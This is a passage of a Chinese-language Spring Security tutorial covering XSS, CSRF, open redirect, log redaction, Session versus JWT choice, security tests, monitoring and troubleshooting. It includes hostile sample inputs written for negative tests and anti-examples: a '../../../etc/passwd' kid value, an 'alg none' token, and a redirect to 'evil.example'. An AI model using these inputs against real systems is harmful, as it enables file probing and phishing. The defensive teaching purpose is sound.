RS256 公钥     → JWKS 公开(它本来就是公开的 — 放错私钥才是事故)
Refresh 哈希密钥 → 同 HS256(库泄漏时防离线爆破)

泄露演练(78节紧急场景的脚本化):
① 从 KMS 启用备用 key(kid=key-emergency)
② JWKS 移除泄露 kid → 全量旧 Token 即刻 401
③ 签发端切 key-emergency → 登录洪峰(容量预案)
④ 审计: 泄露 key 期间签发的 Token 列表(jti 审计, 64节) → 受影响账户通知
用时目标: 30 分钟内完成 ①② — 这套流程没演练过就等于没有
```

## 121. XSS

输出编码、CSP、避免不可信 HTML、依赖安全。HttpOnly 防读取 Token，但不能阻止 XSS 发已认证请求。

实例：15 节“借用”机制的攻击面量化（HttpOnly 之后的残余风险）。

```text
HttpOnly 之后的 XSS 还能做什么(残余风险清单):
① 以用户身份调任意 API(凭证自动附上) — 改邮箱! 改密码前的"当前密码"校验呢?
   → 敏感操作的二次认证(27节)成为 XSS 的最后一道墙
② 读取页面 DOM(余额/消息 → 外传)
③ 钓鱼改页面(伪造"请重新登录"框 → 直接收到明文密码)
→ 防线优先级: ①输出编码(根) ②CSP(限脚本源) ③二次认证(兜底) — 
   HttpOnly 只是"偷不走"不是"用不了"(15节结论的攻击面版本)
```

## 122. CSRF

Cookie 凭据保留 CSRF 防护；Bearer Header 不由浏览器自动携带，风险不同。不要混淆 XSS 与 CSRF。

实例：XSS vs CSRF 的“一图分清”（攻击者需要什么 vs 不需要什么）。

```text
            XSS                      CSRF
攻击者需要   在你的域上执行 JS         只要受害者访问恶意页+已登录
凭据        不需要偷(借用浏览器)       不需要见凭据(Cookie 自动带)
受害动作    任意(读写 DOM+API)         仅"浏览器可发起的请求"(表单/fetch)
防什么      输出编码/CSP              Token/SameSite
混淆现场: "我们加了 CSP 所以 CSRF 不用管" — 两套机制零交集:
  CSP 挡不了表单自动提交(44节电文里没有脚本!) — <form><script>submit 的版本
  换个无脚本形态: <img src=/transfer?...>(GET 误用) — CSP 同样沉默
→ 安全控制按攻击分类, 不按"听起来都在管浏览器"
```

## 123. Open Redirect

登录后 redirect URL 必须白名单或仅允许站内相对路径，并避免用于钓鱼和 OAuth code 泄露。

实例：登录后跳转的三种校验与 OAuth 场景的放大危害。

```java
// ✗ 反面: ?next=/anything 照单全跳
String next = request.getParameter("next");
response.sendRedirect(next);        // next=https://evil.example/fake-login

// ✓ 白名单版:
private static final Set<String> SAFE = Set.of("/tasks", "/profile", "/");
String safe(String next) {
    if (next == null || !next.startsWith("/") || next.startsWith("//")) return "/tasks";
    return SAFE.contains(next) ? next : "/tasks";    // 仅站内相对路径+白名单
}
```

```text
OAuth 场景的放大(正文末句):
redirect_uri 被篡改 → 授权码(code)被发到攻击者 URL → 
  攻击者持 code 完成 token 交换(88节 PKCE 可再挡一道) → 账号接管
→ 授权服务器对 redirect_uri 严格注册制(精确匹配) — open redirect 是它的上游同类病
```

## 124. 日志泄露

不记录 Authorization、Cookie、密码、验证码、完整 JWT/Refresh Token。日志只记录哈希化 jti/session ID 片段和事件元数据。

实例：同一次登录的“两种日志”对照（脱敏前后）。

```text
✗ 危险日志:
[http-1] POST /api/auth/login body={"username":"alice","password":"P@ss"}
[http-1] login ok Authorization=Bearer eyJhbGciOiJSUzI1NiIs...800字符
[http-1] GET /api/tasks Cookie: SESSION=7fA3x9...; XSRF-TOKEN=4a8c
→ 日志聚合系统(多人可读/第三方托管) = 凭据的批发市场

✓ 脱敏日志(等价诊断力, 零凭据):
[http-1] POST /api/auth/login user=alice(result=OK, 耗时245ms)
[http-1] login ok jti=b7f3..9c(iss校验通过)
[http-1] GET /api/tasks session=7fA3**[6字符前缀]** status=200
→ 纪律: 密码/验证码绝不进; Token 记 jti(指纹); Session 记短前缀;
       请求体默认不落日志, 需要时白名单字段+脱敏器中间层
```

---

# 十八、Session 与 JWT 选型

## 125. 对比

| 维度 | Session | JWT Access Token |
|---|---|---|
| 状态 | 服务端保存 | 可自包含离线验证 |
| 注销 | 删除 Session 即时 | Access 通常等过期或查撤销状态 |
| 权限变化 | 下次恢复可实时 | 有效期内可能陈旧 |
| 多实例 | 共享 Store/粘性会话 | 公钥验证较易扩展 |
| Cookie/CSRF | 常用 Cookie，需 CSRF | Header 模式 CSRF 较低；Cookie 模式仍需 |
| 泄露影响 | 到会话失效 | 到 Token 过期/撤销 |
| 复杂度 | 传统 Web 简单 | 刷新、轮换、密钥、撤销更复杂 |

实例：给对比表配“演示实验列”——每行差异都能 curl 出来。

```text
维度             演示(前面哪节的实验)
注销即时性        Session: 31节③(旧Cookie即401) vs JWT: 147节(注销后Token仍用≤5min)
权限实时性        Session: 38节(每次恢复查/踢出立即生效) vs JWT: 65节(撤权延迟=剩余exp)
多实例            Session: 32节(轮询即掉线)→33节(Redis修复) vs JWT: 起两实例都验同一JWKS, 天然过
泄露影响窗口      Session: 29节(到会话过期) vs JWT: 同exp但+denylist可缩短(76节)
→ 面试/评审时: 能把表格每一行还原成实验的人, 才是真做过选型的人
```

## 126. 适合 Session

- 单体/传统 Web。
- 需要即时注销和权限变更。
- 浏览器应用。
- 可维护共享 Session Store。

实例：一个“本该 Session 却上了 JWT”的返工案例推演。

```text
项目画像: 公司内部管理系统(浏览器, 单体, 200 用户, 强需求: 员工离职立即全失效)
误选 JWT 的账单:
  需求"离职即失效" → 74节Q2 → 上了 token_version(77节) 每请求查库
  需求"管理员踢人" → 79节 family 撤销 + denylist(76节)
  最终: JWT 的离线优势全被在线检查抵消, 还多背了 refresh/轮换/密钥三座山
返工: Spring Session + Redis — invalidate() 一行, 四个需求全数天然满足
教训: "即时失效/集中控制"强需求 → 直接 Session(84节场景B同款结论)
```

## 127. 适合 JWT

- 多资源服务器离线验证。
- OAuth/OIDC 架构。
- 服务间标准化 Access Token。
- 短期授权且可接受有效期内陈旧。

实例：开放平台的“100 个验证方”算术（JWT 的主场量化）。

```text
场景: 开放平台 API, 100 家第三方作为资源服务器接入(各种语言)
opaque 方案: 100 家 × 每请求 introspect → 认证服务 QPS = 全网 QPS!
            → 认证服务成为全网单点+流量放大器
JWT 方案: 各家缓存 JWKS → 验签本地完成 → 认证服务只承担签发+轮换
          认证服务 QPS = 登录 QPS(而非业务 QPS) — 三个数量级的差
加分的其余条件: Token 短期(第三方授权本来就 scoped+短期, 65节陈旧可忍)
→ 满足"验证方多+可离线+陈旧可忍"三条 — JWT 的教科书场景
```

## 128. 适合 BFF

浏览器 SPA 需要 OAuth/OIDC，但希望 Token 不进入 JavaScript。BFF 用 HttpOnly Session Cookie，服务端保管 Token。

实例：BFF 的“分工图”（两段式各管什么）。

```text
浏览器 ↔ BFF 段: 第4-6章全套(Session+Redis+CSRF+Cookie 属性)
BFF ↔ APIs 段:  Token 世界(55节 JWKS 验证/70节轮换/77节撤销 — 全在服务端)
BFF 内部:        Token 换取(OAuth code flow)/静默刷新(102节代码在 BFF 跑)

收益再量化(72节表的 BFF 列展开):
  XSS 偷 Token: 0 面(Token 不出服务端)
  CORS: BFF 与前端同站部署 → 114节三份成本清单清空
  刷新竞态(146节): BFF 服务端单飞刷新 — 前端零状态烦恼
成本: BFF 是新部署单元 + Session 治理(Redis/CSRF) — 
     本质: 用"运维一个 BFF"换掉"浏览器端所有 Token 风险" — 团队规模够就划算
```

## 129. 不要把“无状态”当绝对目标

JWT 系统通常仍需要 Refresh Session、用户状态、撤销、密钥和审计。更重要的是正确、安全、可运维。

实例：一个“纯无状态”系统的需求回流（状态无处可逃的清单）。

```text
宣称: "我们纯无状态! 服务器重启零影响, 随便扩容!"
三个月内的需求回流:
① 用户要注销 → 需要 74节方案 → 选了短AT: 还行(真无状态保住了)
② "改密码后把小偷踢下线" → iat 比较 → 用户状态查询(63节) — 状态回来了
③ 运营要"强制下线某用户" → token_version(77节) — 状态回来了
④ refresh 要轮换+重用检测 → refresh_sessions 表(102节) — 状态回来了
⑤ 安全要审计谁在何时登录 → 日志/表 — 状态回来了
终局: 系统有 4 处状态, 只是都不在"验证路径"上(每请求仍离线) — 
     这是合理架构; "零状态"从一开始就是伪目标: 
     正确目标是"验证路径无状态, 治理路径有状态" — 两者服务的需求本来就不同
```

---

# 十九、测试

## 130. 密码测试

- 正确/错误密码。
- 禁用、锁定、未验证账户。
- 哈希升级。
- 时间侧信道和用户枚举响应。
- 限流与锁定恢复。

实例：六个要点的参数化测试类（拷贝即用）。

```java
@ParameterizedTest
@CsvSource({
    "alice, right-pass,   204",      // 正确密码
    "alice, wrong-pass,   401, 用户名或密码错误",   // 错误密码+统一文案
    "nosuch, whatever,    401, 用户名或密码错误",   // 不存在用户: 同文案(11节)!
    "disabled-user, right-pass, 401",               // 禁用账户
})
void loginMatrix(String user, String pass, int expected, String msg) { ... }

@Test void timingSideChannel() {                     // 时间侧信道:
    long t1 = loginAndTime("nosuch", "wrong");       // 不存在的用户
    long t2 = loginAndTime("alice", "wrong");        // 存在但密码错
    assertThat(Math.abs(t1 - t2)).isLessThan(50);    // 耗时差应可忽略
    // (10节 DUMMY_HASH 的验证 — 差异大 = 用户枚举的时间通道)
}

@Test void hashUpgradeOnLogin() {                    // 哈希升级:
    seedUserWithOldHash("{bcrypt}$2a$06$...");
    login("alice", "right-pass");
    assertThat(storedHash()).startsWith("{bcrypt}$2a$10");   // cost 已升级
}

@Test void lockoutRecovery() {                       // 限流恢复:
    for (int i = 0; i < 6; i++) login("alice", "wrong");
    assertThat(login("alice", "right-pass")).isLocked();     // 锁定期内正确密码也拒
    timeTravel(15, MINUTES);
    assertThat(login("alice", "right-pass")).isOk();          // 过期恢复
}
```

## 131. Session 测试

- 登录前后 Session ID 变化。
- Cookie Secure/HttpOnly/SameSite/Path。
- Idle/absolute timeout。
- 注销后旧 Cookie 失效。
- 并发会话限制。
- Redis Session 故障。

实例：六项各自的断言代码（MockMvc/RANDOM_PORT 混搭）。

```java
@Test void sessionIdRotatesOnLogin() throws Exception {       // ① 24节实验自动化
    String before = loginAnonymousAndGetSession();           // 游客会话
    String after = login("alice").sessionCookie();
    assertThat(after).isNotEqualTo(before);
}

@Test void cookieAttributes() throws Exception {              // ② 14节全家桶
    mvc.perform(post("/login").with(user("alice")))
       .andExpect(header().string("Set-Cookie", allOf(
           containsString("__Host-SESSION"), containsString("Secure"),
           containsString("HttpOnly"), containsString("SameSite=Lax"))));
}

@Test void absoluteTimeout() {                                 // ③ 27节
    loginAt("alice", now().minus(13, HOURS));                  // 造一个 13h 前的会话
    getWith(oldSessionCookie()).andExpect(status().isUnauthorized());  // 12h 上限
}

@Test void oldCookieDeadAfterLogout() {                        // ④ 31节③
    String sid = login("alice").sessionCookie();
    logout(sid);
    getWith(sid).andExpect(status().isUnauthorized());
}

@Test void redisDownFailsClosed() {                            // ⑥ 34节
    pauseRedisContainer();
    getWith(anySession()).andExpect(serverError());            // 503, 绝不是 200!
}
```

## 132. CSRF 测试

Cookie 认证下：无 Token 的修改请求失败，正确 Token 成功；登录、注销、文件上传也测试。

实例：四组用例（含 49 节的登录 CSRF）。

```java
@Test void postWithoutTokenRejected() throws Exception {
    mvc.perform(post("/api/tasks").with(user("alice"))
               .contentType(APPLICATION_JSON).content("{}"))
       .andExpect(status().isForbidden());                     // 44节电文复现
}

@Test void postWithTokenSucceeds() throws Exception {
    mvc.perform(post("/api/tasks").with(user("alice")).with(csrf())  // 测试注入Token
               .contentType(APPLICATION_JSON).content(validBody()))
       .andExpect(status().isCreated());
}

@Test void loginEndpointAlsoProtected() throws Exception {     // 49节
    mvc.perform(post("/api/auth/login").contentType(APPLICATION_JSON)
               .content("{\"username\":\"a\",\"password\":\"b\"}"))
       .andExpect(status().isForbidden());                     // 无Token连登录都403
    mvc.perform(post("/api/auth/login").with(csrf()) /*...*/)
       .andExpect(status().is4xxClientError().or(status().is2xxSuccessful()));
}

@Test void logoutProtected() throws Exception {                // 104节
    mvc.perform(post("/api/auth/logout").with(user("alice")))
       .andExpect(status().isForbidden());
}
// 回归锚点: 这组测试是 48节"何时可关闭"的看门人 — 
// 任何"顺手 csrf().disable()"的提交会让它变红(136节)
```

## 133. JWT 测试

- 正确签名。
- 篡改 payload。
- 错误 alg/kid。
- 错 issuer/audience。
- 过期/未来 nbf/时钟偏差。
- 错 token type。
- 已撤销 jti/version。

实例：七种"坏 Token"的生成与断言（一表一套）。

```java
@Test
void rejectsBadTokens() {
    // 每行: 构造方式(教学 JwtEncoder/测试工具) → 预期
    assertRejected(validToken());                                 // 基线: 唯一应通过(反向核对)
    assertRejected(tamperPayload(validToken()));                   // 53节: 改sub → 签名失败
    assertRejected(reSignWith(alg = "none"));                      // 56节: none 拒绝
    assertRejected(withKid("../../../etc/passwd"));                // 57节: 未知kid → 401(无路径副作用)
    assertRejected(signedByOtherIssuer());                         // 60节: 测试环境iss
    assertRejected(audience("report-api"));                        // 61节: 收件人不对
    assertRejected(expired(1, HOURS));                             // 62节①
    assertRejected(notBeforeTomorrow());                           // 62节②
    assertRejected(withTyp("id_token"));                           // 66节: 类型混用
    assertRejected(denylisted(validToken()));                      // 76节: 注销过的jti
    assertRejected(staleVersion(user));                            // 77节: token_version落后
}
// 价值: 这张表 = 58-66节全部机制的回归安全网; 
// 每个新版本升级依赖后跑一遍(库的默认行为变化会被抓住)
```

## 134. Refresh 测试

- 正常轮换。
- 旧 Refresh 重用检测。
- 并发刷新竞态。
- Family 撤销。
- 过期与设备注销。
- Cookie/CSRF。

实例：重用检测与并发竞态的测试代码（70 节时序的自动化）。

```java
@Test void reuseDetectionRevokesFamily() {
    Tokens first = refresh(login().refreshCookie());      // 拿到 pair-2
    Tokens stolen = first;                                 // "贼"复制了 pair-2 的旧值(刷新前的)

    Tokens legit = refresh(first.refreshCookie());         // 正常: 旧换新(pair-3)
    // 贼随后用同一枚旧值:
    assertRejectedRefresh(stolen.refreshCookie());         // 401 + 安全事件
    assertRejectedRefresh(legit.refreshCookie());          // 79节连坐: pair-3 也死了
    assertThat(securityEvents.count("refresh-reuse")).isEqualTo(1);   // 140节告警源
}

@Test void concurrentRefreshSingleWinner() throws Exception {
    String rt = login().refreshCookie();
    var barrier = new CyclicBarrier(2);
    var results = runConcurrently(2, () -> {
        barrier.await();
        return refreshQuietly(rt);                          // 两线程同刷一枚
    });
    // 期望(服务端策略明确, 146节):
    long ok = results.stream().filter(r -> r.status() == 200).count();
    assertThat(ok).isEqualTo(1);                            // 恰一个成功
    // 或: 触发重用检测双败(策略二选一并写进契约文档 — 测试锁定所选)
}
```

## 135. Spring Security 测试

```java
@Test
@WithMockUser(username = "alice", roles = "USER")
void cannotDeleteOthersTask() throws Exception { ... }
```

JWT 可用 `jwt()` request post processor 设置 claims/authorities。必须测试完整验证的集成路径，而不只 Mock Authentication。

实例：`@WithMockUser` 与 `jwt()` 的适用边界（正文最后一句的落地）。

```java
// 快速单测层(Slice): Mock Authentication — 测的是"授权规则"
@Test @WithMockUser(roles = "ADMIN")
void adminCanDelete() throws Exception {
    mvc.perform(delete("/api/tasks/7")).andExpect(status().isNoContent());
}
@Test
void jwtMockWithClaims() throws Exception {
    mvc.perform(get("/api/tasks").with(jwt().jwt(j -> j
            .claim("sub", "user-42").claim("scope", "task.read"))))
       .andExpect(status().isOk());                          // 跳过验证, 直接构造主体
}
// ⚠ 这层的盲区(正文警告): 验签/iss/aud/exp 全部没跑! 
//   @WithMockUser 也能进"配置错误的解码器"环境 — 它测不出 133节的任何一种坏Token

// 完整链路层(RANDOM_PORT + 真实签发):
@Test void fullValidationPath() {
    String token = testAuthServer.issue(user42);            // 真签发(98节教学端点)
    rest.get("/api/tasks", bearer(token)).expect(200);       // 走完 93节全链
    rest.get("/api/tasks", bearer(tamper(token))).expect(401); // 真解码器拦截
}
// 组合纪律: 规则矩阵用 Mock(快), 
//          验证器行为(133节表)必须全链 — 两层互补, 不能只留前一层
```

## 136. 安全回归

建立自动测试防止：关闭 CSRF、放开 `anyRequest`、接受错误 audience、Cookie 丢 Secure、日志输出 Token。

实例：“配置漂移看门狗”测试类（五个事故形态各一条）。

```java
@Test                              // ① CSRF 被悄悄关掉?
void csrfStillEnabled() throws Exception {
    mvc.perform(post("/api/tasks").with(user("a")).contentType(APPLICATION_JSON)
               .content("{}")).andExpect(status().isForbidden());
}                                  // 通过 = 有人加了 csrf().disable() — 红灯

@Test                              // ② anyRequest 被 permitAll?
void nothingIsWideOpen() throws Exception {
    mvc.perform(get("/api/admin/users")).andExpect(status().is4xxClientError());
    // 未认证访问敏感路径必须 401/403, 200 即事故
}

@Test                              // ③ audience 校验还在?
void wrongAudienceRejected() {
    assertRejected(audience("other-api"));        // 133节基线之一
}

@Test                              // ④ Cookie 丢 Secure?
void cookieSecurityAttributesHold() throws Exception {
    mvc.perform(post("/login").with(user("a")))
       .andExpect(header().string("Set-Cookie", containsString("Secure")));
}                                  // 131节②的常态化 = 回归化

@Test                              // ⑤ 日志吐凭据?
void logsContainNoCredentials() throws Exception {
    login("alice", "secret-P@ss");
    assertThat(capturedLogs()).doesNotContain("secret-P@ss")   // 密码
        .doesNotContain("Bearer eyJ")                            // 完整Token
        .doesNotContain("SESSION=");                             // 会话全值
}
// 这个类是 CI 的最后一道: 它不测功能, 专测"安全的默认没有被顺手改坏"
```

---

# 二十、监控与审计

## 137. 认证事件

记录：

- 登录成功/失败原因类别。
- MFA 挑战。
- Session/Refresh 创建与撤销。
- 密码和权限变更。
- Token 重用检测。
- 管理员操作。

实例：一个结构化事件流的样例（一天的安全时间线重建素材）。

```jsonl
{"t":"10:00:01","e":"LOGIN_OK","user":"alice","ip":"203.0.113.7","device":"Chrome/Win"}
{"t":"10:00:01","e":"SESSION_CREATED","sid":"7fA3**","ttl":1800}
{"t":"10:05:12","e":"LOGIN_FAIL","user":"bob","reason":"BAD_CREDENTIALS","ip":"198.51.100.9"}
{"t":"10:05:30","e":"LOGIN_FAIL","user":"bob","reason":"RATE_LIMITED","ip":"198.51.100.9"}
{"t":"10:06:00","e":"MFA_CHALLENGE","user":"bob","method":"TOTP","result":"OK"}
{"t":"11:20:00","e":"REFRESH_REUSE","user":"charlie","family":"f-017"}        ← 140节告警源!
{"t":"11:20:01","e":"FAMILY_REVOKED","family":"f-017","cause":"reuse"}
{"t":"15:00:00","e":"PASSWORD_CHANGED","user":"charlie","by":"self"}
{"t":"15:00:01","e":"TOKEN_VERSION_BUMP","user":"charlie","from":3,"to":4}
{"t":"16:30:00","e":"ADMIN_FORCE_LOGOUT","target":"dave","by":"admin-1"}      ← 管理员操作
```

```text
重建能力自检: 拿这 9 行能回答 —
  alice 今天登录成功过吗(✓) / bob 被限流后用 MFA 找回(✓) 
  charlie 的 token 为什么全失效(11:20 被偷→家族撤销; 15:00 改密) (✓)
  → 事件流的设计标准: 事后能"讲出完整故事"(审计的本职)
```

## 138. 隐私与脱敏

IP、设备和用户标识属于敏感数据。明确保留期限和访问权限。绝不记录密码或完整凭据。

实例：一段“日志保留策略”配置模板（合规的落地面）。

```yaml
app:
  audit:
    retention:
      auth-events: 180d        # 认证事件: 半年(安全调查窗口)
      admin-ops: 365d          # 管理操作: 一年(审计要求)
      ip-address: 90d          # 90天后 IP 置空(隐私最小化) — 重写/归档任务
    access:
      viewers: "security-team" # 谁能查(不是全体开发!)
    redaction:
      - password               # 永不
      - Authorization          # 永不(124节)
      - full-token
      - "ip: after 90d -> 'REDACTED'"
# 原则的配置化: "保留期限/访问权限"不是口头政策 — 有数字、有任务、有角色控制
```

## 139. 指标

- 登录成功率/失败率。
- 按原因分类失败。
- 活跃 Session 数。
- Token refresh 成功/重用/撤销。
- 401/403 比率。
- JWK 获取失败和验证延迟。
- Session Store 延迟/错误。

用户 ID 不适合做指标标签，避免高基数。

实例：七个指标的“一条业务线”读法（同一故障的不同投影）。

```text
场景: 凌晨 3 点认证服务 JWK 轮换次序配错(97节反面)
投影:
  JWK 获取失败     ▲▲▲           ← 最先亮(直接症状)
  401 比率         5% → 60%      ← 3 分钟后(用户侧表现)
  登录成功率       正常!          ← 注意: 登录用的是签发链路, 没坏 — 
                                    这个"正常"是定位线索(问题在验证端)
  验证延迟         +2ms(缓存未命中重拉) 
  refresh 成功率   正常(102节链路不经资源服务器JWKS)
→ 五个指标拼出"轮换次序"这个根因; 
  高基数红线(正文): 全程用 reason/status 打标签, 绝不用 userId(一个用户一个序列=爆炸)
```

## 140. 告警

暴力破解、Refresh 重用、签名失败激增、JWK 不可达、Session Store 故障、管理员异常登录应触发告警。

实例：六类告警的“阈值与响应动作”表（值是示例，需按业务调）。

```text
告警                  触发条件(示例)              响应
暴力破解              同一账号失败>10次/5min      自动锁定+通知用户(12节)
                      同 IP 失败>100次/5min       封 IP(临时)
Refresh 重用          任意一次(f-xxx)             立即! 家族已自动撤销 — 
                                                  人工确认是否真实攻击(137节事件)
签名失败激增          5min 内 > 基线×10           排查: 轮换次序? 攻击伪造?(119节)
JWK 不可达            连续失败 > 3 次             认证服务/网络 — 预留缓存 TTL 内修复窗口
Session Store 故障    Redis 错误率 > 1%           34节预案(fail-closed下的容量)
管理员异常登录        admin 角色 + 新设备/新地域   二次确认(短信/等待期)
→ 设计共性: 每条告警都绑定"自动止血+人工确认"双动作 — 
   只报不处置的告警三个月后就会被静音
```

---

# 二十一、常见故障排查

## 141. 登录成功但下一请求 401

Session：Cookie 未发送、Domain/Path/SameSite/Secure 不匹配、Session 未持久化。JWT：Header 缺失、Token 过期、issuer/audience/key 错误。

实例：一条“分叉决策树”（每步一条验证命令）。

```text
症状: POST /login 204 ✓ → GET /api/tasks 401 ✗

【Session 分支】
S1 响应里真有 Set-Cookie 吗?       curl -v 看 < Set-Cookie: ...   无→后端没发(43节持久化?)
S2 浏览器存了吗?                   DevTools → Application → Cookies  无→属性被拒(21节前缀/SameSite)
S3 下个请求带了吗?                 Network 里请求头 Cookie:        无→Domain/Path 不匹配(18/19节)
S4 带了但服务器不认?               Redis 里 keys 查该 SID          无→序列化/实例隔离(33节)
   有→lastAccessedTime 在动?        否→过期配置(27节)

【JWT 分支】
J1 请求带 Authorization 了吗?       Network/抓包                    无→前端拦截器丢失(刷新竞态146节)
J2 Token 过期了吗?                 手动 decode 看 exp(51节命令)     过→刷新链路问题(102节)
J3 验证器说什么?                   401 的 error description(93节表) ← 最快路径!
   iss 不匹配→60节 / aud→61节 / 签名→57节(环境串了)
→ 症状相同, 病因 8 种; 401 响应体+抓包两件工具定生死
```

## 142. 前端拿不到 Set-Cookie

浏览器脚本不能读取 Set-Cookie Header，这是安全设计。应观察浏览器 Cookie 面板和后续请求是否携带。跨源还需 credentials 和 CORS。

实例：三种“以为拿不到”的真相排查。

```text
报障: "fetch 登录后 response.headers.get('set-cookie') 是 null!"
真相①(最常见): 这就是设计 — JS 永远读不到 Set-Cookie(它是 HttpOnly 的运送通道)
  正确姿势: 看 Cookie 面板(Application→Cookies)有没有新增行
真相②: 面板里也没有 →
  a. 跨源 fetch 没写 credentials:'include' → 浏览器拒绝保存跨源 Set-Cookie(112节①)
  b. SameSite=None 但没 Secure(114节) → 浏览器拒收
  c. __Host- 前缀但属性不合规(21节) → 拒收
真相③: 面板有, 但"后续请求没带" → Path/Domain 范围(141节S3)
→ 排障口诀: 别问 JS, 问浏览器面板 — Set-Cookie 的裁判是浏览器, 不是代码
```

## 143. 跨域 Cookie 不发送

检查：HTTPS、SameSite=None、Secure、credentials include、精确 allowed origin、第三方 Cookie 策略和 Domain。

实例：七查清单的“一行命令版”（预检+实发各一次）。

```bash
# ① 预检(服务端 CORS 回什么):
curl -i -X OPTIONS https://api.example.com/api/tasks \
  -H 'Origin: https://app.example.com' -H 'Access-Control-Request-Method: GET'
# 必须: Access-Control-Allow-Origin: https://app.example.com (精确!不能*)
#       Access-Control-Allow-Credentials: true
# ② 实发(浏览器模拟):
curl -i https://api.example.com/api/tasks \
  -H 'Origin: https://app.example.com' -b 'SESSION=7fA3...'
# ③ 检查 Set-Cookie 是否带: SameSite=None; Secure(两者必须成对!)
# ④ 前端代码: credentials: 'include'(fetch) / withCredentials: true(axios)
# ⑤ 第三方 Cookie: Safari 全局拒绝/Chrome 逐步限制 →
#    开发者可测, 用户端不可用 — 这是架构级问题, 修法是同站/BFF(114节)
```

## 144. CSRF 403

检查请求是否为修改方法、Token 是否创建/发送、Cookie 是否刷新、登录后 Token 是否旋转、Filter Chain 是否匹配。

实例：403 的“五问速查”（每问一个 DevTools 动作）。

```text
① 请求方法对吗?        Network 看一眼 — 疑难杂症半数是"以为 POST 实际 GET"(预检失败降级)
② Token Cookie 存在吗? Application → Cookies → XSRF-TOKEN 有值?
   无 → 首个 GET 请求是否发生了(47节的发放时机: 需要先有一次 GET)
③ Header 带了吗?       请求头里 X-XSRF-TOKEN — 
   ✗ 高频: 前端只在"部分请求"加了拦截器(白名单漏了新接口)
④ 值过期了吗?          登录/会话刷新后 Token 轮换(47节) — 
   旧页面的旧 Token 提交 → 拿新 Token 重试即通(前端需处理"403→重取→重发")
⑤ Filter Chain 匹配吗? 自定义 SecurityFilterChain 的 matcher 是否覆盖该路径(110节反例)
→ 403 响应本身常带线索: "Invalid CSRF Token"vs"Missing CSRF token" — 先读再查
```

## 145. JWT 在某服务有效、另一服务无效

检查 issuer、audience、JWK 缓存、时钟、算法白名单、key rotation 和代理是否转发 Authorization。

实例：七因子的“对表定位法”（A 过 B 不过的逐项 diff）。

```text
拿到两服务的配置 diff 开除法:
□ audiences: A=task-api B=report-api — Token 的 aud=task-api → B 拒(61节)
             ← 最常见! "同一个 Token 全网通用"从来不是默认
□ issuer-uri: A 配了 B 没配(或指向不同环境)
□ JWK 缓存: B 还拿着旧缓存(kid 查不到) → 重启 B/等 TTL(97节)
□ clock skew: B 的机器时钟漂移大 → exp 误判(62节, NTP!)
□ 算法白名单: A 接受 ES256, B 只配了 RS256(56节①)
□ 轮换窗口: B 的 JWKS 还没含新 key(78节日程错位)
□ 代理: B 前面的网关把 Authorization 头吃了(重写规则) — 
        直接 curl B(绕过代理)对比即可证伪
→ 七项一个 YAML diff + 一次绕代理 curl 基本收工
```

## 146. 刷新偶发失败

可能是并发刷新导致 Rotation 竞争。前端应单飞刷新，服务端要有明确并发策略和重用检测。

实例：竞态时序 + 前端单飞的实现（双端各自的修复）。

```text
竞态现场(两个并发请求同时发现 AT 过期):
req-1: 旧RT ─┐
req-2: 旧RT ─┴→ 服务端: 一个成功(标记used), 另一个= "旧值再现" → 重用检测!
             → 若无宽限: family 连坐 → 全端被迫重登 ✗(偶发, 用户骂" randomly 掉线")
```

```javascript
// 前端修复: 单飞(single-flight)刷新 — 全局只发一次:
let refreshing = null;
async function ensureToken() {
    if (atStillValid()) return;
    if (!refreshing) {
        refreshing = doRefresh()              // 第一个发现者发起
            .finally(() => { refreshing = null; });
    }
    return refreshing;                         // 后来者共用同一个 Promise
}
// 服务端配套(正文"明确并发策略"): 重用检测给 30s 宽限幂等
//   (宽限内同值返回同一新对, 而不是判攻击) — 双端一起做才稳
```

## 147. 注销后 JWT 仍可用

这是自包含 Access Token 的预期，除非使用 denylist/version 在线检查。缩短 Access 生命周期或明确即时撤销方案。

实例：把这个“故障工单”转化为“产品决策单”。

```text
工单: "用户点退出后, 拿旧 Token 还能调 5 分钟接口, 是 bug 吗?"
回答流程:
① 这是第 74 节决策树的入口问题 — 不是 bug, 是设计参数
② 业务确认: 5 分钟窗口对该 API 可接受吗?
   可接受 → 关单(附 75 节说明), 文档化"注销生效延迟≤AT寿命"
   不可接受 → 上 denylist(76节, 该 API 的验证器加一条) — 
             只给敏感 API 加, 别全站(83节成本)
③ 给支持团队的口径: "退出后最长 X 分钟内旧会话令牌可能残留, 
   敏感操作有二次认证兜底(27节)" — 工单变 FAQ
```

## 148. Session Redis 中对象反序列化失败

部署版本改变类结构。Session 中保存稳定、小型结构，使用兼容序列化；发布期间允许旧 Session 或按计划强制重新登录。

实例：一次发布事故的时间线与两种发布策略。

```text
事故时间线:
T0  v2 部署: UserPrincipal 类加了字段(还改了包名)
T1  老用户请求 → Redis 里的 v1 会话反序列化 → ClassNotFound/字段错位
T2  该用户请求 500(不是 401!) — 集中爆发在发布后第一个访问高峰
T3  紧急方案: 清空 Redis sessions → 全员重新登录(可用性损失换恢复)

预防(两种发布策略, 择一):
策略A 兼容序列化(42节 JSON 序列化的红利):
  v2 代码能读 v1 JSON(新字段给默认值) → 发布无感 — 团队持续交付选这个
  纪律: Session 对象只加可选字段不删字段不挪包名
策略B 计划性强制重登:
  发布窗口选低峰; 发布后主动清 sessions; 提前公告"X 日 Y 点需重新登录"
  适合: 迭代节奏慢/内部系统
共同底线(26节): Session 里别放臃肿/多态对象 — 放"稳定小结构"让两种策略都可行
```

---

# 二十二、综合项目：双模式认证任务 API

## 149. 项目目标

分别实现两条独立配置：

1. 浏览器 Session + Redis Session。
2. API JWT Resource Server + Refresh Rotation。

不要在同一 Filter Chain 中随意混合，使用不同路径或配置 Profile 进行清晰实验。

实例：双模式的“链路分工图”（两条 Chain 各管哪个前缀）。

```java
@Configuration
public class DualModeSecurity {

    @Bean @Order(1)
    SecurityFilterChain apiChain(HttpSecurity http) throws Exception {      // /api/**
        return http
            .securityMatcher("/api/**")
            .sessionManagement(s -> s.sessionCreationPolicy(STATELESS))
            .csrf(CsrfConfigurer::disable)        // Bearer-only(48节四项清单已过)
            .authorizeHttpRequests(a -> a.anyRequest().authenticated())
            .oauth2ResourceServer(o -> o.jwt(Customizer.withDefaults()))
            .build();
    }

    @Bean @Order(2)
    SecurityFilterChain webChain(HttpSecurity http) throws Exception {     // /app/** 浏览器
        return http
            .securityMatcher("/app/**", "/login", "/logout")
            .authorizeHttpRequests(a -> a.anyRequest().authenticated())
            .formLogin(Customizer.withDefaults())   // CSRF 默认开启(Cookie 模式!)
            .build();
    }
}
// 两条链物理隔离的即时收益: 
